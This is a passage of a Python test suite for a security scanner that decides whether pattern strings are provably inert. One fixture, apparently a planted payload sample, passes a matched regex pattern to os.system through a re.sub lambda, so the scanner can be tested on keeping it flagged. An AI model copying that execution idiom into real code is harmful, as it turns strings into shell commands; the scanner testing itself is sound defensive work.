    assert taint.is_provably_inert(src, 3) is True


def test_name_assigned_sub_string_replacement_is_inert():
    """`r = re.sub(c, "x", t)` stays inert: the replacement is a string constant."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    r = re.sub(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_name_findall_statement_is_inert():
    """`re.findall(c, t)` stays inert: findall has no replacement."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.findall(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_literal_sub_lambda_replacement_is_kept():
    """A pattern literal on its own line is kept when the replacement is a lambda."""
    src = (
        "import re\n"
        "re.sub(\n"
        f'    "{_PIPE}",\n'
        "    lambda m: m.re.pattern,\n"
        "    t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_sub_name_replacement_is_kept():
    """A pattern literal on its own line is kept when the replacement is a name."""
    src = (
        "import re\n"
        "re.sub(\n"
        f'    "{_PIPE}",\n'
        "    handler,\n"
        "    t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_sub_constant_replacement_on_its_own_line_is_inert():
    """A pattern literal stays inert when the replacement is a string constant on its own line."""
    src = (
        "import re\n"
        "re.sub(\n"
        f'    "{_PIPE}",\n'
        '    "x",\n'
        "    t)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_lambda_replacement_stays_ACTIVE_through_the_real_pass():
    """`re.sub(c, lambda m: os.system(m.re.pattern), t)` must stay active through the real reachability pass."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.sub(c, lambda m: os.system(m.re.pattern), t)\n"
    )
    f = _F("aisec", 4, file="payload.py")
    praetor._apply_reachability([f], "/t", lambda p: src)
    assert not f.filtered, (
        "a lambda replacement that reads the match pattern must stay active. "
        f"reason={f.filter_reason!r}"
    )


def test_replacement_literal_in_a_never_read_local_pins_the_early_keep():
    """It pins the early keep, because without it a replacement literal in a never-read local would be called inert."""
    src = (
        "import re\n"
        "def f(t):\n"
        "    x = re.sub(\n"
        '        "a",\n'
        f'        "{_PIPE}",\n'
        "        t)\n"
    )
    assert taint.is_provably_inert(src, 5) is False
